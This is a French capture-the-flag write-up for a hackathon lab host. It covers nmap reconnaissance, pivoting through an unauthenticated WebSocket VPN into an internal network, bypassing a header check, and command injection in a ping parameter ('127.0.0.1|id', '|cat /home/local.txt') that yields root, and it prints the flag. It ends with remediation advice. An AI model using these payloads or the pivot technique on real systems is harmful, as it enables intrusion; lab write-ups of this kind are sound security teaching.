# Write-up — HackShield Hackathon 2026 · Dubai · `10.8.0.100`

| | |
|---|---|
| **Cible externe** | `10.8.0.100` (via VPN `tun0`, Kali `10.8.0.3`) |
| **Cible interne** | `10.0.0.8` (atteinte par pivot) |
| **Résultat** | Exécution de commande **root** sur l'hôte interne + récupération du flag |
| **Flag** | `flag_0786b071_c470_40b1_8a3d_24cd84a48363` |
| **Date** | 2026-12-09 |

---

## 1. Résumé exécutif

L'hôte externe `10.8.0.100` expose un service **WSVPN** (VPN de couche 3 sur WebSocket) sur
le port `8088`. Ce service relaie les paquets IP du client vers un **réseau interne
`10.0.0.0/24`** non routable directement.

En reconstruisant un client TCP par-dessus ce tunnel, on atteint une application web interne
(`10.0.0.8:8080`, Flask) protégée par un simple en-tête `X-Username`. Une de ses routes
(`/admin?ip=`) passe son paramètre sans filtrage à la commande système `ping`, ce qui
donne une **injection de commande exécutée en tant que root**. Le flag est lu dans
`/home/local.txt`.

**Chemin d'attaque :**

```
[Kali 10.8.0.3]
   │ tun0
   ▼
[10.8.0.100:8088]  WSVPN  (WebSocket → tunnel IP L3)
   │ paquets IP bruts encapsulés dans des trames WS
   ▼
[10.0.0.8:8080]  App Flask  →  /admin?ip=  →  ping -c 2 <x>  →  RCE (root)
   ▼
/home/local.txt  →  FLAG
```

---

## 2. Reconnaissance

### 2.1 Scan de ports — `10.8.0.100`

```
$ nmap -Pn -sS -p- --min-rate 2000 10.8.0.100
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
8088/tcp open  radan-http

$ nmap -sV -sC -p 21,22,8088 10.8.0.100
21/tcp   open  ftp     vsftpd 3.0.5                         # anonyme refusé
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10     # Ubuntu 22.04
8088/tcp open  http    Golang net/http server
```

- FTP : login anonyme **refusé** (`530 Login incorrect`).
- SSH : pas de creds → écarté.
- **8088** : serveur Go — surface principale.

### 2.2 Analyse du service 8088

Toutes les routes renvoient `404`, sauf `/link` :

```
$ curl -i http://10.8.0.100:8088/link
HTTP/1.1 400 Bad Request
Failed to assign the X-Username header: The username is either invalid or empty.
```

Le serveur dérive l'en-tête `X-Username` à partir du **paramètre de requête `username`**
(contrôlé par le client). En le fournissant, la requête devient un **upgrade WebSocket** :

```
$ curl http://10.8.0.100:8088/link?username=admin
Bad Request
websocket: the client is not using the websocket protocol: 'upgrade' token not found...
```

Handshake WebSocket réussi — message d'accueil :

```
HTTP/1.1 101 Switching Protocols
{"Message":"Welcome to WSVPN: Host Details on http://10.0.0.8"}
```

→ Service **WSVPN** pointant vers un hôte interne `10.0.0.8`.

---

## 3. Analyse du protocole WSVPN

Observations successives sur la connexion WebSocket (`ws://10.8.0.100:8088/link?username=admin`) :

1. Après le message d'accueil, le serveur **n'envoie plus rien** et attend une entrée.
2. Toute trame **texte** envoyée fait **tomber** la connexion.
3. Une trame **binaire** est **acceptée** (connexion maintenue).
4. En envoyant un paquet **IP/ICMP echo** (scapy) vers `10.0.0.8` en trame binaire, on reçoit
   un **echo-reply** → c'est un **VPN de couche 3 (TUN)** qui route nos paquets IP.
   La source IP peut être **arbitraire** (`10.0.0.9`, `172.16.0.2`… tout fonctionne).
5. Les réponses ARP (couche 2) restent sans effet → confirmé **L3**, pas L2.

### Point technique clé — réassemblage du flux

Le tunnel ne respecte **pas** la correspondance 1 trame WS = 1 paquet IP. Il transmet un
**flux d'octets continu** de paquets IP bruts : un paquet IP de `totlen=246` octets peut
arriver découpé sur deux trames WS (ex. `200` + `46` octets).

**Solution :** bufferiser tous les octets reçus et découper les paquets IP en lisant le champ
`Total Length` (octets 2–3 de l'en-tête IPv4). Implémenté dans `exploits/wsvpn.py` →
`Tunnel.recv_ip()`.

Sans l'accès root (configurer une interface TUN exige `CAP_NET_ADMIN`, mot de passe sudo
requis), on implémente une **pile TCP en userspace** (scapy) par-dessus le WebSocket :
SYN → SYN/ACK → ACK → PSH/ACK (requête) → lecture/ACK → FIN.

---

## 4. Énumération interne (via le tunnel)

### 4.1 Scan SYN de `10.0.0.8`

```
$ python3 exploits/ws_synscan.py
  8080/tcp  OPEN
```

(Les ports 80, 443, 22, 21… sont fermés — seul `8080` est ouvert.)

### 4.2 Application `10.0.0.8:8080`

```
$ http_get("10.0.0.8", "/", port=8080)
HTTP/1.1 403 Forbidden
Username verification failed
```

Avec l'en-tête `X-Username: admin` :

```
HTTP/1.1 200 OK
Server: Werkzeug/3.0.4 Python/3.12.6
Welcome To The Administrator Page
```

→ Application **Flask** avec un contrôle d'accès trivial sur `X-Username: admin`
(seule la valeur `admin` passe ; `root`, `guest`, `administrator` → 403).

### 4.3 Découverte des routes

| Route | Réponse |
|-------|---------|
| `/` | `Welcome To The Administrator Page` |
| `/api` | `{"message":"This is an API used to check the local machine availability"}` |
| `/admin` | `400 No IP address provided!` → attend `?ip=` |

```
$ /admin?ip=127.0.0.1
<pre>PING 127.0.0.1 (127.0.0.1): 56 data bytes ...</pre>
```

→ La route exécute `ping` sur l'IP fournie.

---

## 5. Exploitation — Injection de commande (RCE root)

Le paramètre `ip` est concaténé directement dans un appel shell `ping -c 2 <ip>`,
sans aucune validation.

**Preuve de concept :**

```
GET /admin?ip=127.0.0.1|id        (X-Username: admin)
→ uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),...
```

Séparateurs fonctionnels : `;`, `&&`, `|`. L'application tourne en **root**.

**Récupération du flag :**

```
GET /admin?ip=127.0.0.1|cat /home/local.txt      (X-Username: admin)
→ flag_0786b071_c470_40b1_8a3d_24cd84a48363
```

---

## 6. Flag

```
flag_0786b071_c470_40b1_8a3d_24cd84a48363
```

---

## 7. Vulnérabilités & remédiations

| # | Vulnérabilité | Gravité | Remédiation |
|---|---------------|---------|-------------|
| 1 | **WSVPN** expose un pivot L3 vers le réseau interne sans authentification réelle (le `username` est fixé par le client) | Critique | Authentifier la connexion WSVPN (certif/jeton serveur) ; restreindre les réseaux/destinations joignables ; ne pas dériver l'identité d'un paramètre contrôlé par le client |
| 2 | **Contrôle d'accès trivial** sur l'app interne (`X-Username: admin` suffit) | Élevée | Authentification réelle côté serveur ; ne jamais faire confiance à un en-tête fourni par le client |
| 3 | **Injection de commande** dans `/admin?ip=` (`ping -c 2 <ip>`) | Critique | Ne pas invoquer de shell ; valider l'IP (regex/`ipaddress`) ; utiliser `subprocess` avec liste d'arguments sans `shell=True` |
| 4 | **Service exécuté en root** | Élevée | Principe de moindre privilège : exécuter l'app sous un compte dédié non privilégié |

---

## 8. Artefacts

| Fichier | Rôle |
|---------|------|
| `scans/nmap_allports.txt`, `scans/nmap_services.txt` | Scans nmap |
| `exploits/wsvpn.py` | Client TCP-over-WSVPN réutilisable (`http_get(dst, path, port, extra_hdrs=...)`) |
| `exploits/ws_synscan.py` | Scanner SYN interne via le tunnel |
| `exploits/ws_l3probe.py`, `ws_bin.py`, `ws_fuzz.py`, `ws_probe.py` | Scripts d'analyse du protocole |
| `loot/flag_local.txt` | Le flag |
| `notes/recon_10.8.0.100.md` | Notes de recon |
